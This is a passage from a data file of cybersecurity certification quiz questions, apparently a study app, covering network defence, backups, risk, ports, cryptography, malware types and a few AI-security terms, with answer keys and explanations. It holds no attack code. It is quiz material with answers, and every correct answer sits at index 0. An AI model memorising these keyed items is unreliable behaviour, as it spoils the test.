      prompt: "Which protocol encrypts DNS queries inside standard HTTPS traffic on TCP port 443 to prevent local network eavesdropping?",
      options: [
        "DoH (DNS over HTTPS)",
        "DoT (DNS over TLS)",
        "DNSSEC",
        "mDNS"
      ],
      answerIndex: 0,
      explanation: "DoH encapsulates DNS queries inside HTTPS on port 443, whereas DoT uses dedicated TCP port 853."
    },
    {
      id: "sec-82",
      domain: "Network Security",
      type: "mc",
      prompt: "Which IPsec protocol provides confidentiality (encryption) as well as integrity and authentication for IP packets?",
      options: [
        "ESP (Encapsulating Security Payload)",
        "AH (Authentication Header)",
        "IKEv1",
        "GRE"
      ],
      answerIndex: 0,
      explanation: "ESP encrypts and authenticates packet payloads, whereas Authentication Header (AH) provides integrity without encryption."
    },
    {
      id: "sec-83",
      domain: "Network Security",
      type: "mc",
      prompt: "Which firewall architecture inspects HTTP/HTTPS traffic at Layer 7 to block SQL injection, XSS, and OWASP Top 10 web attacks?",
      options: [
        "WAF (Web Application Firewall)",
        "Stateless Packet Filter",
        "Forward Proxy",
        "Layer 2 Bridge"
      ],
      answerIndex: 0,
      explanation: "A WAF parses HTTP requests, headers, and payloads to detect and block application-layer web attacks."
    },
     {
      id: "sec-84",
      domain: "Network Security",
      type: "mc",
      prompt: "Which VPN configuration routes only corporate subnet traffic through the encrypted tunnel while sending general internet traffic directly through the user's local ISP?",
      options: [
        "Split Tunneling",
        "Full Tunneling",
        "Reverse Tunneling",
        "GRE Encapsulation"
      ],
      answerIndex: 0,
      explanation: "Split tunneling reduces VPN bandwidth load by routing only internal destination traffic over the corporate tunnel."
    },
    {
      id: "sec-85",
      domain: "Network Security",
      type: "mc",
      prompt: "Which network design places public-facing web and mail servers in an isolated perimeter subnet separated from the internal LAN by firewalls?",
      options: [
        "Screened Subnet (DMZ)",
        "Air-Gapped Enclave",
        "Management VLAN",
        "Loopback Interface"
      ],
      answerIndex: 0,
      explanation: "A screened subnet isolates internet-facing services so a compromised web server does not automatically expose the internal network."
    },
    {
      id: "sec-86",
      domain: "Network Security",
      type: "mc",
      prompt: "Which switch security feature shuts down a port immediately if it receives a Bridge Protocol Data Unit from an unauthorized switch plugged into an access port?",
      options: [
        "BPDU Guard",
        "DHCP Snooping",
        "Port Security",
        "802.1X"
      ],
      answerIndex: 0,
      explanation: "BPDU Guard protects Spanning Tree topology by disabling edge ports if someone connects an unauthorized switch."
    },
    {
      id: "sec-87",
      domain: "Network Security",
      type: "mc",
      prompt: "Which switch feature restricts the maximum number of MAC addresses allowed on a single physical port to prevent MAC flooding attacks?",
      options: [
        "Port Security",
        "SPAN / Port Mirroring",
        "LACP",
        "VTP Pruning"
      ],
      answerIndex: 0,
      explanation: "Port Security binds allowed MAC addresses to a switch port and blocks or shuts down the port if an attacker floods random MACs."
    },
    {
      id: "sec-88",
      domain: "Network Security",
      type: "mc",
      prompt: "Which proxy configuration sits in front of backend web servers to handle TLS termination, load balancing, and caching for incoming client requests?",
      options: [
        "Reverse Proxy",
        "Forward Proxy",
        "SOCKS5 Client",
        "Transparent Bridge"
      ],
      answerIndex: 0,
      explanation: "A reverse proxy intercepts incoming external traffic on behalf of internal servers, hiding backend IP addresses and offloading TLS."
    },
    {
      id: "sec-89",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which endpoint security solution continuously monitors process behavior, memory activity, and file modifications to detect and isolate advanced threats?",
      options: [
        "EDR (Endpoint Detection and Response)",
        "FIM (File Integrity Monitoring)",
        "MDM (Mobile Device Management)",
        "HIPS Signature Filter"
      ],
      answerIndex: 0,
      explanation: "EDR records behavioral telemetry on endpoints so analysts and automated rules can detect and contain post-exploitation activity."
    },
    {
      id: "sec-90",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which security control monitors critical system binaries and configuration files by comparing current cryptographic hashes against a known-good baseline?",
      options: [
        "FIM (File Integrity Monitoring)",
        "DLP (Data Loss Prevention)",
        "NAC (Network Access Control)",
        "UEBA"
      ],
      answerIndex: 0,
      explanation: "File Integrity Monitoring detects unauthorized edits to sensitive files by alerting whenever file hashes change unexpectedly."
    },
    {
      id: "sec-91",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which analytics capability establishes behavioral baselines for accounts and hosts to alert on anomalies such as unusual login hours or abnormal data downloads?",
      options: [
        "UEBA (User and Entity Behavior Analytics)",
        "Stateful Packet Inspection",
        "Static Code Analysis",
        "Certificate Pinning"
      ],
      answerIndex: 0,
      explanation: "UEBA uses statistical baselines and machine learning to spot insider threats and compromised accounts acting out of character."
    },
    {
      id: "sec-92",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which backup strategy copies only files modified since the most recent full backup, requiring only two backup sets (the last full and latest backup) to restore?",
      options: [
        "Differential Backup",
        "Incremental Backup",
        "Snapshot Copy",
        "Synthetic Archive"
      ],
      answerIndex: 0,
      explanation: "Differential backups capture all changes since the last full backup, making restoration faster than chaining multiple incremental backups."
    },
    {
      id: "sec-93",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which backup strategy copies only files changed since the last backup of ANY type (full or incremental), minimizing daily backup window time?",
      options: [
        "Incremental Backup",
        "Differential Backup",
        "Full Backup",
        "Mirror Backup"
      ],
      answerIndex: 0,
      explanation: "Incremental backups copy only changes since the previous backup job, saving storage and time but requiring the full chain to restore."
    },
    {
      id: "sec-94",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which backup rule recommends keeping at least three copies of data across two different storage media types, with at least one copy stored offsite or immutable?",
      options: [
        "3-2-1 Backup Rule",
        "RAID 10 Standard",
        "RPO Zero Policy",
        "Chain of Custody Rule"
      ],
      answerIndex: 0,
      explanation: "The 3-2-1 rule protects against hardware failure, site disasters, and ransomware by maintaining an isolated offsite/immutable copy."
    },
    {
      id: "sec-95",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which vulnerability management concept involves applying temporary safeguards—such as WAF virtual patching or strict ACLs—when an official vendor patch cannot be installed immediately?",
      options: [
        "Compensating Control",
        "Risk Transference",
        "Risk Acceptance",
        "False Positive Triage"
      ],
      answerIndex: 0,
      explanation: "Compensating controls lower exploitability to an acceptable level until the primary remediation (patching) can occur."
    },
    {
      id: "sec-96",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which type of vulnerability scan logs into target servers using read-only service credentials to inspect installed packages, registry keys, and missing OS patches accurately?",
      options: [
        "Credentialed (Authenticated) Scan",
        "Uncredentialed External Scan",
        "Passive Traffic Sniffing",
        "TCP SYN Discovery Scan"
      ],
      answerIndex: 0,
      explanation: "Credentialed scans inspect local system configurations directly, uncovering missing patches that external port scans cannot see."
    },
    {
      id: "sec-97",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "An organization purchases a cybersecurity insurance policy to offset financial losses from a potential data breach. Which risk response strategy is this?",
      options: [
        "Risk Transference",
        "Risk Avoidance",
        "Risk Mitigation",
        "Risk Acceptance"
      ],
      answerIndex: 0,
      explanation: "Purchasing cyber insurance or outsourcing high-risk processing shifts financial liability to a third party."
    },
    {
      id: "sec-98",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "A company decides to shut down a legacy unencrypted FTP service completely because the cost of securing it outweighs its business value. Which risk strategy is this?",
      options: [
        "Risk Avoidance",
        "Risk Transference",
        "Risk Acceptance",
        "Risk Mitigation"
      ],
      answerIndex: 0,
      explanation: "Risk avoidance eliminates the risk entirely by stopping the activity or retiring the vulnerable system."
    },
     {
      id: "sec-99",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which metric defines the maximum tolerable amount of data loss measured backward in time before a disaster occurs (e.g., losing no more than 1 hour of transactions)?",
      options: [
        "RPO (Recovery Point Objective)",
        "RTO (Recovery Time Objective)",
        "MTTR (Mean Time to Repair)",
        "SLA (Service Level Agreement)"
      ],
      answerIndex: 0,
      explanation: "RPO dictates backup frequency by defining how much data an organization can afford to lose measured backward in time."
    },
    {
      id: "sec-100",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which process identifies an organization's mission-essential functions, critical dependencies, and the financial or operational consequences of disruption?",
      options: [
        "BIA (Business Impact Analysis)",
        "Penetration Test",
        "Vulnerability Scan",
        "Change Management Review"
      ],
      answerIndex: 0,
      explanation: "A Business Impact Analysis determines criticality tiers, RTO/RPO targets, and financial impact for business processes."
    },
    {
      id: "sec-101",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which contractual agreement defines technical security controls, encryption standards, breach notification timelines, and audit rights between a company and a third-party vendor?",
      options: [
        "ISA / Security Addendum (Interconnection Security Agreement)",
        "NDA (Non-Disclosure Agreement)",
        "Acceptable Use Policy (AUP)",
        "Rules of Engagement (RoE)"
      ],
      answerIndex: 0,
      explanation: "An ISA or vendor security addendum formalizes technical safeguards, data handling obligations, and breach reporting requirements."
    },
    {
      id: "sec-102",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which privacy role is legally responsible for determining the purposes and means of processing personal data under regulations like GDPR?",
      options: [
        "Data Controller",
        "Data Processor",
        "Data Custodian",
        "Privacy Auditor"
      ],
      answerIndex: 0,
      explanation: "The Data Controller decides why and how personal data is processed, whereas a Data Processor handles data on the controller's behalf."
    },
    {
      id: "sec-103",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which technical privacy control irreversibly removes or aggregates identifying fields in a dataset so individuals cannot be re-identified during analytics?",
      options: [
        "Data Anonymization",
        "Data Encryption at Rest",
        "Role-Based Access Control",
        "File Integrity Monitoring"
      ],
      answerIndex: 0,
      explanation: "Anonymization permanently strips or generalizes PII so records can no longer be linked back to specific individuals."
    },
    {
      id: "sec-104",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which administrative control requires employees in sensitive financial or IT roles to take consecutive time off while another staff member covers their duties, helping uncover ongoing fraud?",
      options: [
        "Mandatory Vacation",
        "Separation of Duties",
        "Least Privilege",
        "Background Screening"
      ],
      answerIndex: 0,
      explanation: "Mandatory vacation forces temporary handover of duties, making it difficult for an insider to conceal unauthorized activity."
    },
    {
      id: "sec-105",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for HTTP (unencrypted web traffic):",
      answers: ["80"],
      explanation: "HTTP transmits unencrypted web requests and responses over TCP port 80."
    },
    {
      id: "sec-106",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for standard unencrypted LDAP directory queries:",
      answers: ["389"],
      explanation: "Standard LDAP uses TCP/UDP port 389, while encrypted LDAPS uses TCP port 636."
    },
    {
      id: "sec-107",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for authenticated SMTP email submission with STARTTLS:",
      answers: ["587"],
      explanation: "TCP port 587 is the standard port for authenticated mail submission upgraded with STARTTLS encryption."
    },
    {
      id: "sec-108",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default UDP port number used for DNS over QUIC or DNS over TLS (DoT):",
      answers: ["853"],
      explanation: "DNS over TLS (DoT) and DNS over QUIC (DoQ) use dedicated port 853, whereas DoH uses TCP 443."
    },
    {
      id: "sec-109",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default UDP port number used by TFTP (Trivial File Transfer Protocol):",
      answers: ["69"],
      explanation: "TFTP provides lightweight, unauthenticated file transfers over UDP port 69, often used for PXE network booting."
    },
    {
      id: "sec-110",
      domain: "Cloud & Virtualization",
      type: "mc",
      prompt: "Under the Cloud Shared Responsibility Model for Infrastructure as a Service (IaaS), which layer is the CUSTOMER responsible for patching and securing?",
      options: [
        "Guest Operating System, applications, and IAM configurations",
        "Physical data center perimeter and biometric locks",
        "Underlying hypervisor firmware and physical host servers",
        "Physical storage array cabling"
      ],
      answerIndex: 0,
      explanation: "In IaaS, the cloud provider secures the physical facility and hypervisor, while the customer manages guest OS patches, firewall rules, and data."
    },
    {
      id: "sec-111",
      domain: "Cloud & Virtualization",
      type: "mc",
      prompt: "Which security risk occurs when an attacker exploits a flaw in a hypervisor to break out of a guest virtual machine and access the underlying host or neighboring VMs?",
      options: [
        "VM Escape",
        "VM Sprawl",
        "Resource Exhaustion",
        "Shadow IT"
      ],
      answerIndex: 0,
      explanation: "VM escape breaches hypervisor isolation, allowing code inside one virtual machine to interact directly with the host OS."
    },
    {
      id: "sec-112",
      domain: "Cloud & Virtualization",
      type: "mc",
      prompt: "Which cloud security practice defines firewall rules, VPC networks, and IAM policies in version-controlled declarative templates so infrastructure is deployed consistently?",
      options: [
        "Infrastructure as Code (IaC)",
        "Serverless Computing",
        "Container Orchestration",
        "Multi-Tenancy"
      ],
      answerIndex: 0,
      explanation: "Infrastructure as Code (using tools like Terraform or CloudFormation) enables repeatable, auditable, and automated security configurations."
    },
    {
      id: "sec-113",
      domain: "Application & Endpoint Security",
      type: "mc",
      prompt: "Which mobile security configuration restricts corporate email and documents inside an encrypted workspace separate from personal apps on a BYOD phone?",
      options: [
        "Containerization (Work Profile)",
        "Full Device Wipe",
        "Geofencing",
        "Jailbreaking"
      ],
      answerIndex: 0,
      explanation: "Containerization isolates corporate apps and data on BYOD devices so IT can wipe work data without touching personal photos or messages."
    },
    {
      id: "sec-114",
      domain: "Threats & AI Security",
      type: "mc",
      prompt: "An attacker crafts a prompt that tricks an enterprise AI chatbot into revealing its confidential system instructions and internal API tool definitions. What is this attack?",
      options: [
        "Prompt Extraction / System Prompt Leakage",
        "Model Inversion",
        "ARP Cache Poisoning",
        "SYN Flood"
      ],
      answerIndex: 0,
      explanation: "Prompt extraction manipulates an LLM into outputting its hidden system prompt or developer instructions."
    },
    {
      id: "sec-115",
      domain: "Threats & AI Security",
      type: "mc",
      prompt: "An organization blocks employees from pasting proprietary source code and customer PII into public generative AI websites using browser-level monitoring. Which control is this?",
      options: [
        "Data Loss Prevention (DLP)",
        "Dynamic ARP Inspection (DAI)",
        "Port Security",
        "Network Access Control (NAC)"
      ],
      answerIndex: 0,
      explanation: "DLP inspects outbound web uploads and clipboard paste events to stop sensitive data from leaving the organization."
    },
    {
      id: "sec-116",
      domain: "Threats & AI Security",
      type: "mc",
      prompt: "Which security risk arises when a developer relies on an LLM to suggest software packages and unknowingly installs a non-existent library name that an attacker has registered with malware?",
      options: [
        "AI Package Hallucination / Slopsquatting",
        "Session Fixation",
        "Clickjacking",
        "VLAN Hopping"
      ],
      answerIndex: 0,
      explanation: "Attackers monitor recurring package names hallucinated by coding LLMs and publish malicious packages under those exact names."
    },
    {
      id: "sec-117",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which standard defines the structure of public-key digital certificates used in TLS/HTTPS and enterprise PKI?",
      options: [
        "X.509",
        "X.25",
        "IEEE 802.11",
        "RFC 1918"
      ],
      answerIndex: 0,
      explanation: "X.509 is the international standard defining public key certificate formats, fields, and revocation extensions."
    },
    {
      id: "sec-118",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which DNS record type allows a domain owner to specify which Certificate Authorities (CAs) are authorized to issue TLS certificates for that domain?",
      options: [
        "CAA (Certification Authority Authorization)",
        "TXT",
        "MX",
        "SRV"
      ],
      answerIndex: 0,
      explanation: "A CAA record prevents unauthorized or compromised CAs from issuing certificates for your domain."
    },
    {
      id: "sec-119",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which symmetric block cipher algorithm uses a 128-bit block size and supports key lengths of 128, 192, or 256 bits?",
      options: [
        "AES (Advanced Encryption Standard)",
        "DES (Data Encryption Standard)",
        "RSA",
        "SHA-256"
      ],
      answerIndex: 0,
      explanation: "AES encrypts 128-bit data blocks using 128-, 192-, or 256-bit keys and is the global standard for symmetric encryption."
    },
    {
      id: "sec-120",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which cryptographic function combines a secret key with a message hash to verify both data integrity and sender authenticity?",
      options: [
        "HMAC (Hash-based Message Authentication Code)",
        "Base64 Encoding",
        "CRC32 Checksum",
        "PBKDF2 Salt"
      ],
      answerIndex: 0,
      explanation: "HMAC uses a shared secret key alongside a cryptographic hash function (such as HMAC-SHA256) to authenticate messages."
    },
    {
      id: "sec-121",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which key derivation function intentionally applies thousands of hashing iterations to slow down brute-force password guessing?",
      options: [
        "PBKDF2 / bcrypt",
        "MD5",
        "SHA-1",
        "ROT13"
      ],
      answerIndex: 0,
      explanation: "Key stretching algorithms like PBKDF2, bcrypt, and Argon2 increase computational cost per guess to defeat offline cracking."
    },
    {
      id: "sec-122",
      domain: "Network Security",
      type: "mc",
      prompt: "Which secure architecture combines SD-WAN networking with cloud-native security services such as SWG, CASB, FWaaS, and ZTNA into a single cloud-delivered model?",
      options: [
        "SASE (Secure Access Service Edge)",
        "RAID (Redundant Array of Independent Disks)",
        "MPLS",
        "BGP"
      ],
      answerIndex: 0,
      explanation: "SASE converges wide-area networking and cloud security enforcement close to distributed users and branch offices."
    },
    {
      id: "sec-123",
      domain: "Network Security",
      type: "mc",
      prompt: "Which wireless attack sends forged management frames to force a client off an access point so an attacker can capture the WPA2 4-way handshake upon reconnection?",
      options: [
        "Deauthentication Flood",
        "Bluesnarfing",
        "Evil Twin Beacon",
        "NFC Relay"
      ],
      answerIndex: 0,
      explanation: "Unencrypted 802.11 deauth frames kick clients off an AP; Protected Management Frames (802.11w) mitigate this attack."
    },
    {
      id: "sec-124",
      domain: "Network Security",
      type: "mc",
      prompt: "Which firewall capability tracks active TCP/UDP connection states (such as SYN, ESTABLISHED) and automatically permits return traffic for valid outbound sessions?",
      options: [
        "Stateful Packet Inspection",
        "Stateless ACL Filtering",
        "ARP Inspection",
        "DNS Sinkholing"
      ],
      answerIndex: 0,
      explanation: "Stateful firewalls maintain a session state table to validate whether incoming packets belong to an established connection."
    },
    {
      id: "sec-125",
      domain: "Network Security",
      type: "mc",
      prompt: "Which technique redirects malicious domain queries on an internal DNS server to a controlled non-routable IP address to block malware C2 callbacks?",
      options: [
        "DNS Sinkholing",
        "DNS Zone Transfer",
        "Split-Horizon DNS",
        "Reverse DNS Lookup"
      ],
      answerIndex: 0,
      explanation: "DNS sinkholing resolves known malicious domains to an internal sinkhole server, severing C2 communication and identifying infected hosts."
    },
    {
      id: "sec-126",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which digital forensics concept documents every person who handled, transferred, or analyzed physical or digital evidence from seizure to courtroom?",
      options: [
        "Chain of Custody",
        "Order of Volatility",
        "Legal Hold",
        "Data Retention Schedule"
      ],
      answerIndex: 0,
      explanation: "Chain of custody logs establish accountability and prove evidence was never tampered with or left unattended."
    },
    {
      id: "sec-127",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which directive suspends normal automated data deletion and backup rotation policies when litigation or a regulatory investigation is anticipated?",
      options: [
        "Legal Hold",
        "Right to Erasure",
        "Data Minimization",
        "Acceptable Use Policy"
      ],
      answerIndex: 0,
      explanation: "A legal hold preserves all relevant emails, logs, and files to prevent spoliation of evidence during legal proceedings."
    },
    {
      id: "sec-128",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which vulnerability classification framework assigns standardized names to known software flaws (such as CVE-2026-12345)?",
      options: [
        "CVE (Common Vulnerabilities and Exposures)",
        "CVSS (Common Vulnerability Scoring System)",
        "CWE (Common Weakness Enumeration)",
        "CPE (Common Platform Enumeration)"
      ],
      answerIndex: 0,
      explanation: "CVE assigns unique public identifiers to specific vulnerabilities, while CWE categorizes the underlying software weakness type."
    },
       {
      id: "sec-129",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for unencrypted FTP control commands:",
      answers: ["21"],
      explanation: "FTP uses TCP port 21 for control commands and TCP port 20 for active-mode data transfers."
    },
    {
      id: "sec-130",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for standard unencrypted SMTP mail routing between servers:",
      answers: ["25"],
      explanation: "SMTP relays email messages between mail servers over TCP port 25."
    },
    {
      id: "sec-131",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for unencrypted POP3 email retrieval:",
      answers: ["110"],
      explanation: "Plaintext POP3 downloads email over TCP port 110 (encrypted POP3S uses TCP port 995)."
    },
    {
      id: "sec-132",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for unencrypted IMAP email access:",
      answers: ["143"],
      explanation: "Plaintext IMAP operates over TCP port 143 (encrypted IMAPS uses TCP port 993)."
    },
    {
      id: "sec-133",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default UDP port number used by DHCP servers to listen for client discovery broadcasts:",
      answers: ["67"],
      explanation: "DHCP servers listen on UDP port 67 and clients receive responses on UDP port 68."
    },
    {
      id: "sec-134",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "Which authentication protocol uses a symmetric key, three-way challenge-response handshake, and avoids transmitting plaintext passwords over the wire?",
      options: [
        "CHAP (Challenge-Handshake Authentication Protocol)",
        "PAP (Password Authentication Protocol)",
        "Telnet",
        "HTTP Basic Auth"
      ],
      answerIndex: 0,
      explanation: "CHAP authenticates peers using periodic cryptographic challenges without ever sending the password across the link."
    },
    {
      id: "sec-135",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "In Kerberos authentication, which ticket is issued by the Key Distribution Center (KDC) after initial login and later used to request access to specific application servers?",
      options: [
        "TGT (Ticket-Granting Ticket)",
        "CRL (Certificate Revocation List)",
        "SAML Assertion",
        "Session Cookie"
      ],
      answerIndex: 0,
      explanation: "The Authentication Service issues a TGT, which the client presents to the Ticket-Granting Service (TGS) to obtain service tickets."
    },
    {
      id: "sec-136",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "Which IAM practice automatically provisions, updates, and deprovisions user accounts across SaaS applications when an employee is hired, promoted, or terminated in HR?",
      options: [
        "Identity Lifecycle Management (SCIM)",
        "Credential Stuffing",
        "Privilege Escalation",
        "Password Spraying"
      ],
      answerIndex: 0,
      explanation: "Automated identity lifecycle management (often using SCIM) prevents orphaned accounts when employees leave or change roles."
    },
    {
      id: "sec-137",
      domain: "Threats & Vulnerabilities",
      type: "mc",
      prompt: "An attacker compromises a legitimate user's browser session cookie over an unencrypted Wi-Fi network and replays it to impersonate the user without knowing their password. Which attack is this?",
      options: [
        "Session Hijacking (Sidejacking)",
        "SQL Injection",
        "Buffer Overflow",
        "DNS Amplification"
      ],
      answerIndex: 0,
      explanation: "Session hijacking steals an active session token; HTTPS and the `Secure` and `HttpOnly` cookie flags mitigate it."
    },
    {
      id: "sec-138",
      domain: "Threats & Vulnerabilities",
      type: "mc",
      prompt: "Which vulnerability occurs when a program writes more data into a fixed-length memory allocation than it can hold, overwriting adjacent memory and potentially executing arbitrary code?",
      options: [
        "Buffer Overflow",
        "Directory Traversal",
        "Cross-Site Scripting",
        "Open Redirect"
      ],
      answerIndex: 0,
      explanation: "Buffer overflows corrupt adjacent stack or heap memory; ASLR, DEP/NX, and memory-safe languages help prevent exploitation."
    },
    {
      id: "sec-139",
      domain: "Threats & Vulnerabilities",
      type: "mc",
      prompt: "Which operating system memory protection randomizes the locations of stack, heap, and libraries in address space so exploits cannot jump to predictable memory addresses?",
      options: [
        "ASLR (Address Space Layout Randomization)",
        "Secure Boot",
        "BitLocker",
        "UAC (User Account Control)"
      ],
      answerIndex: 0,
      explanation: "ASLR randomizes memory layout on each execution, breaking hardcoded return addresses used in buffer overflow exploits."
    },
    {
      id: "sec-140",
      domain: "Threats & Vulnerabilities",
      type: "mc",
      prompt: "Which malware category disguises itself as legitimate software (such as a free PDF utility or system updater) to trick users into installing it manually?",
      options: [
        "Trojan Horse",
        "Worm",
        "Logic Bomb",
        "Boot Sector Virus"
      ],
      answerIndex: 0,
      explanation: "A Trojan relies on social engineering by masquerading as useful software rather than self-replicating like a worm."
    },
    {
      id: "sec-141",
      domain: "Threats & Vulnerabilities",
      type: "mc",
      prompt: "Which malware type self-replicates across networks automatically by exploiting unpatched vulnerabilities without requiring user interaction?",
      options: [
        "Worm",
        "Trojan",
        "Spyware",
        "Adware"
      ],
      answerIndex: 0,
      explanation: "Worms spread autonomously from host to host over network connections without needing a human to open a file."
    },
    {
      id: "sec-142",
      domain: "Threats & Vulnerabilities",
      type: "mc",
      prompt: "A disgruntled developer embeds hidden code inside a payroll application scheduled to wipe database tables 90 days after their account is disabled. What is this called?",
      options: [
        "Logic Bomb",
        "Rootkit",
        "Keylogger",
        "Ransomware"
      ],
      answerIndex: 0,
      explanation: "A logic bomb lies dormant until a specific trigger condition—such as a date, event, or account removal—executes the payload."
    },
    {
      id: "sec-143",
      domain: "Threats & Vulnerabilities",
      type: "mc",
      prompt: "Which stealth malware modifies OS kernel structures or bootloader components to hide processes, files, and network connections from administrators and antivirus tools?",
      options: [
        "Rootkit",
        "Adware",
        "Bloatware",
        "Screen Scraper"
      ],
      answerIndex: 0,
      explanation: "Kernel and boot-level rootkits subvert low-level OS APIs to conceal their presence; Secure Boot and offline remediation help counter them."
    },
      {
      id: "sec-144",
      domain: "Network Security",
      type: "mc",
      prompt: "Which network attack floods a target server with half-open TCP connection requests while spoofing source IP addresses to exhaust the server's connection state table?",
      options: [
        "SYN Flood",
        "Smurf Attack",
        "ARP Spoofing",
        "MAC Flooding"
      ],
      answerIndex: 0,
      explanation: "A SYN flood leaves TCP handshakes incomplete (SYN -> SYN-ACK without final ACK), exhausting server backlog queues; SYN cookies mitigate it."
    },
    {
      id: "sec-145",
      domain: "Network Security",
      type: "mc",
      prompt: "Which DDoS technique sends small spoofed UDP queries to open DNS resolvers or NTP servers so that much larger responses flood the victim's IP address?",
      options: [
        "Reflection and Amplification Attack",
        "BGP Route Flap",
        "VLAN Hopping",
        "Bluejacking"
      ],
      answerIndex: 0,
      explanation: "Amplification attacks abuse connectionless UDP protocols where a tiny spoofed request triggers a massive reply directed at the target."
    },
    {
      id: "sec-146",
      domain: "Network Security",
      type: "mc",
      prompt: "Which security appliance or cloud service decrypts, inspects, and re-encrypts outbound employee web traffic to enforce URL filtering and block malware downloads?",
      options: [
        "SWG (Secure Web Gateway) with TLS Inspection",
        "Layer 2 Unmanaged Switch",
        "NTP Stratum Server",
        "DHCP Relay Agent"
      ],
      answerIndex: 0,
      explanation: "A Secure Web Gateway acts as a forward proxy that inspects outbound HTTP/HTTPS traffic for policy violations and malicious payloads."
    },
    {
      id: "sec-147",
      domain: "Network Security",
      type: "mc",
      prompt: "Which wireless encryption protocol introduced CCMP (AES-based encryption) to replace the vulnerable TKIP protocol used in original WPA?",
      options: [
        "WPA2",
        "WEP",
        "WPS",
        "RADIUS"
      ],
      answerIndex: 0,
      explanation: "WPA2 standardized AES-CCMP for strong wireless confidentiality and integrity, replacing RC4-based WEP and TKIP."
    },
    {
      id: "sec-148",
      domain: "Network Security",
      type: "mc",
      prompt: "In an enterprise Wi-Fi deployment using WPA3-Enterprise, which protocol handles user authentication against an internal directory via a RADIUS server?",
      options: [
        "802.1X / EAP (e.g., EAP-TLS or PEAP)",
        "Pre-Shared Key (PSK)",
        "Captive Portal HTTP",
        "WPS PIN"
      ],
      answerIndex: 0,
      explanation: "Enterprise Wi-Fi uses 802.1X with Extensible Authentication Protocol (EAP) so each user authenticates with unique credentials or certificates."
    },
    {
      id: "sec-149",
      domain: "Architecture & Resilience",
      type: "mc",
      prompt: "Which disaster recovery site option provides a pre-configured facility with power, cooling, and network connectivity, but requires hardware and backups to be installed before operations resume?",
      options: [
        "Cold Site",
        "Hot Site",
        "Warm Site",
        "Mobile Recovery Trailer"
      ],
      answerIndex: 0,
      explanation: "A cold site has basic utilities and floor space ready at low cost, whereas a warm site has partial hardware and a hot site mirrors live operations."
    },
    {
      id: "sec-150",
      domain: "Architecture & Resilience",
      type: "mc",
      prompt: "Which RAID level stripes data across at least three disks with distributed parity so the array survives any single drive failure without data loss?",
      options: [
        "RAID 5",
        "RAID 0",
        "RAID 1",
        "JBOD"
      ],
      answerIndex: 0,
      explanation: "RAID 5 uses block-level striping with distributed parity across 3+ disks to tolerate one disk failure (RAID 0 has zero fault tolerance)."
    },
    {
      id: "sec-151",
      domain: "Architecture & Resilience",
      type: "mc",
      prompt: "Which high-availability load balancing method routes incoming client requests to whichever backend server currently has the fewest active open connections?",
      options: [
        "Least Connections",
        "Round Robin",
        "Static IP Pinning",
        "Random Drop"
      ],
      answerIndex: 0,
      explanation: "Least Connections dynamically distributes traffic to the least burdened server, preventing overload when session lengths vary."
    },
    {
      id: "sec-152",
      domain: "Application & Endpoint Security",
      type: "mc",
      prompt: "Which HTTP response header prevents a browser from rendering a web page inside an `<iframe>` on another domain, blocking clickjacking attacks?",
      options: [
        "X-Frame-Options / Content-Security-Policy (frame-ancestors)",
        "Strict-Transport-Security (HSTS)",
        "Access-Control-Allow-Origin",
        "Cache-Control: no-store"
      ],
      answerIndex: 0,
      explanation: "Setting `X-Frame-Options: DENY` or CSP `frame-ancestors 'none'` prevents attackers from embedding your site in transparent frames."
    },
    {
      id: "sec-153",
      domain: "Application & Endpoint Security",
      type: "mc",
      prompt: "Which HTTP response header instructs browsers to connect to a website exclusively over HTTPS for a specified duration, preventing SSL stripping downgrades?",
      options: [
        "Strict-Transport-Security (HSTS)",
        "X-Content-Type-Options",
        "Referrer-Policy",
        "ETag"
      ],
      answerIndex: 0,
      explanation: "HSTS forces browsers to automatically upgrade all HTTP requests for that domain to HTTPS."
    },
    {
      id: "sec-154",
      domain: "Application & Endpoint Security",
      type: "mc",
      prompt: "Which secure coding practice defends against Cross-Site Request Forgery (CSRF) on state-changing web forms?",
      options: [
        "Anti-CSRF Synchronizer Tokens and SameSite=Strict/Lax cookies",
        "Disabling TLS 1.3",
        "Storing passwords in localStorage",
        "Using GET requests for password resets"
      ],
      answerIndex: 0,
      explanation: "Unpredictable per-session CSRF tokens and `SameSite` cookie attributes prevent unauthorized cross-origin state-changing requests."
    },
    {
      id: "sec-155",
      domain: "Application & Endpoint Security",
      type: "mc",
